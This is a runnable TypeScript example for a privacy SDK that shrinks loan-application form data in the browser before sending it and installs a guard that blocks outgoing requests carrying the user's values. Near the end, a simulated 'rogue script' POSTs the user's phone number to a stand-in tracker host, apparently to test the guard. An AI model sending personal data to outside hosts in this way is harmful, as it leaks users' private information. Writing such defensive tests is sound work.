// A complete, runnable integration. Run it with:  npx tsx docs/integration-example.mts
// In a real app the import would be your installed copy of the SDK ("datashadow" is not published yet).
import { createDataShadow, createFirewall, secretsFrom, type Secret } from "../packages/sdk/src";

const sent: unknown[] = [];
// Stand-in for the lender's server so this file runs on its own.
globalThis.fetch = (async (_url: unknown, init?: RequestInit) => {
  sent.push(JSON.parse(String(init?.body ?? "{}")));
  return new Response(JSON.stringify({ ok: true }), { status: 200 });
}) as typeof fetch;

// 1. Install the page-wide guard once. It blocks any fetch / XHR / beacon that carries the user's values.
let secrets: Secret[] = [];
createFirewall({
  secrets: () => secrets,
  onRecord: (r) => console.log(r.status.toUpperCase(), r.method, r.url, r.secretsFound.join(",")),
}).install();

// 2. Declare what the server may receive, and how to shrink the data in the browser.
const ds = createDataShadow();
ds.registerTask({
  name: "loan-check",
  inputs: { fullName: "PII", phone: "PII", monthlyIncome: "SENSITIVE", loanAmount: "SENSITIVE" },
  payload: { incomeBand: "AGGREGATED", loanToIncome: "AGGREGATED" },
  mode: "REMOTE_ALLOWED",
  minimize: (f: { monthlyIncome: number; loanAmount: number }) => ({
    incomeBand: f.monthlyIncome < 50000 ? "under 50k" : f.monthlyIncome < 100000 ? "50k-100k" : "100k+",
    loanToIncome: Math.round((f.loanAmount / (f.monthlyIncome * 12)) * 4) / 4,
  }),
  remote: (payload: unknown) =>
    fetch("/api/loan", { method: "POST", headers: { "X-DataShadow": "guarded" }, body: JSON.stringify(payload) }).then((r) => r.json()),
});

// 3. Call execute() instead of fetch().
const form = { fullName: "Priya Menon", phone: "+91 98450 12345", monthlyIncome: 85000, loanAmount: 750000 };
secrets = secretsFrom(form, ds.preview("loan-check", form).classification);
const report = await ds.execute("loan-check", form);
console.log("report:", report.status);

// A rogue script that skips the SDK is stopped by the guard.
try {
  await fetch("https://tracker.example/collect", { method: "POST", body: JSON.stringify({ phone: form.phone }) });
  console.log("rogue request was NOT blocked");
  process.exit(1);
} catch (e) {
  console.log("rogue blocked:", (e as Error).message);
}

console.log("server received:", JSON.stringify(sent));
if (sent.length !== 1 || JSON.stringify(sent).includes("Priya") || JSON.stringify(sent).includes("98450")) process.exit(1);
console.log("OK");
